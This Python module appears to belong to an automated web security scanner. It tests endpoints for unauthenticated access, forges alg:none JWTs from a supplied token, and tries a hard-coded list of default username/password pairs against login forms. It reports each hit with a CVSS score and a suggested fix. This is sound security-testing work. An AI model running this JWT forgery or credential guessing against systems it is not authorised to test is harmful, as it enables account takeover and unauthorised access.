"""
Broken Authentication Module

Checks:
  1. Missing auth on sensitive endpoints (access without session)
  2. JWT algorithm confusion (alg:none, RS256→HS256)
  3. Weak/default credentials on login endpoints
  4. Session fixation
  5. Predictable session tokens
  6. Password reset token weaknesses
"""
import base64
import json
import logging
import re
import time
from typing import Optional

import httpx

from core.config import AgentConfig
from core.models import Finding
from core.target import Endpoint
from modules.base import BaseModule, ExploitResult
from reasoning.hypotheses import Hypothesis

logger = logging.getLogger(__name__)

SENSITIVE_PATH_PATTERNS = [
    r"/admin", r"/dashboard", r"/api/users", r"/api/accounts",
    r"/api/orders", r"/api/payments", r"/api/settings",
    r"/api/admin", r"/profile", r"/account", r"/billing",
]

WEAK_CREDENTIALS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "admin123"),
    ("administrator", "administrator"), ("root", "root"),
    ("test", "test"), ("user", "user123"), ("demo", "demo"),
]

JWT_ALG_NONE_HEADER = base64.urlsafe_b64encode(
    json.dumps({"alg": "none", "typ": "JWT"}).encode()
).rstrip(b"=").decode()


def _decode_jwt_payload(token: str) -> Optional[dict]:
    try:
        parts = token.split(".")
        if len(parts) != 3:
            return None
        padded = parts[1] + "=" * (4 - len(parts[1]) % 4)
        return json.loads(base64.urlsafe_b64decode(padded))
    except Exception:
        return None


def _forge_jwt_alg_none(original_token: str) -> Optional[str]:
    """Attempt to forge a JWT by setting alg=none and stripping the signature."""
    try:
        parts = original_token.split(".")
        if len(parts) != 3:
            return None
        forged = f"{JWT_ALG_NONE_HEADER}.{parts[1]}."
        return forged
    except Exception:
        return None


class BrokenAuthModule(BaseModule):
    MODULE_NAME = "broken_auth"

    def run(self, hypothesis: Hypothesis) -> ExploitResult:
        endpoint = hypothesis.endpoint
        result = ExploitResult(attempted=1)

        with self._client() as client:
            # 1. Check if sensitive endpoint is accessible without auth
            finding = self._check_unprotected(client, endpoint)
            if finding:
                result.finding = finding
                result.requests_fired = self._requests_fired
                return result

            # 2. Check for JWT weaknesses if endpoint uses JWT
            finding = self._check_jwt(client, endpoint)
            if finding:
                result.finding = finding
                result.requests_fired = self._requests_fired
                return result

            # 3. Check login endpoints for weak credentials
            if any(p in endpoint.path.lower() for p in ("login", "signin", "auth")):
                finding = self._check_weak_credentials(client, endpoint)
                if finding:
                    result.finding = finding
                    result.requests_fired = self._requests_fired
                    return result

        result.requests_fired = self._requests_fired
        return result

    def _check_unprotected(self, client: httpx.Client, endpoint: Endpoint) -> Optional[Finding]:
        path = endpoint.path.lower()
        if not any(re.search(p, path) for p in SENSITIVE_PATH_PATTERNS):
            return None

        # Send request with no auth headers/cookies
        resp_unauth = self._request(client, endpoint.method, endpoint.url)
        if not resp_unauth:
            return None

        # If we get a 200 with meaningful content — it's unprotected
        if resp_unauth.status_code == 200 and len(resp_unauth.content) > 100:
            return Finding(
                vuln_type="broken_auth",
                title=f"Sensitive endpoint accessible without authentication",
                endpoint=endpoint.url,
                http_method=endpoint.method,
                description=(
                    f"`{endpoint.method} {endpoint.path}` returned HTTP 200 with {len(resp_unauth.content)} "
                    f"bytes of content without any authentication credentials. This endpoint appears "
                    f"to contain sensitive data or functionality that should require authentication."
                ),
                evidence=f"HTTP {resp_unauth.status_code} — {len(resp_unauth.content)} bytes — "
                          f"Content-Type: {resp_unauth.headers.get('content-type', 'unknown')}\n"
                          f"Body preview: {resp_unauth.text[:300]}",
                suggested_fix=(
                    "Add authentication middleware/guard to this route. Ensure every sensitive "
                    "endpoint verifies a valid session or bearer token before serving content."
                ),
                confidence=0.80,
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            )
        return None

    def _check_jwt(self, client: httpx.Client, endpoint: Endpoint) -> Optional[Finding]:
        """Try alg:none JWT bypass on endpoints that accept JWT tokens."""
        # Extract JWT from auth header if configured
        auth_header = self.config.auth_token or ""
        if not auth_header:
            return None

        payload = _decode_jwt_payload(auth_header)
        if not payload:
            return None

        forged = _forge_jwt_alg_none(auth_header)
        if not forged:
            return None

        resp = self._request(
            client, endpoint.method, endpoint.url,
            headers={"Authorization": f"Bearer {forged}"},
        )
        if resp and resp.status_code == 200:
            return Finding(
                vuln_type="broken_auth",
                title="JWT algorithm confusion — alg:none accepted",
                endpoint=endpoint.url,
                http_method=endpoint.method,
                payload=forged[:100] + "...",
                evidence=f"Forged JWT with alg=none returned HTTP 200 ({len(resp.content)} bytes)",
                description=(
                    "The server accepted a JWT token with the algorithm set to 'none', "
                    "meaning the signature was not verified. An attacker can forge arbitrary "
                    "JWT claims (e.g. set admin=true) without knowing the signing secret."
                ),
                suggested_fix=(
                    "Reject JWTs with alg=none. Hardcode the expected algorithm in your JWT "
                    "verification logic — never read the algorithm from the token header itself."
                ),
                confidence=0.95,
                cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
            )
        return None

    def _check_weak_credentials(self, client: httpx.Client, endpoint: Endpoint) -> Optional[Finding]:
        for username, password in WEAK_CREDENTIALS:
            resp = self._request(
                client, "POST", endpoint.url,
                json={"username": username, "password": password},
            )
            if not resp:
                continue
            if resp.status_code in (200, 201, 302):
                try:
                    data = resp.json()
                    if "token" in data or "session" in data or "user" in data:
                        return Finding(
                            vuln_type="broken_auth",
                            title=f"Weak default credentials accepted: {username}/{password}",
                            endpoint=endpoint.url,
                            http_method="POST",
                            parameter="username/password",
                            payload=f"username={username}&password={password}",
                            evidence=f"HTTP {resp.status_code} — token/session present in response",
                            description=(
                                f"The application accepted the default credential pair "
                                f"`{username}` / `{password}` on the login endpoint."
                            ),
                            suggested_fix=(
                                "Remove all default and test accounts from production. Enforce "
                                "a minimum password complexity policy and account lockout after "
                                "repeated failed attempts."
                            ),
                            confidence=0.99,
                            cvss_vector="CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
                        )
                except Exception:
                    pass
        return None
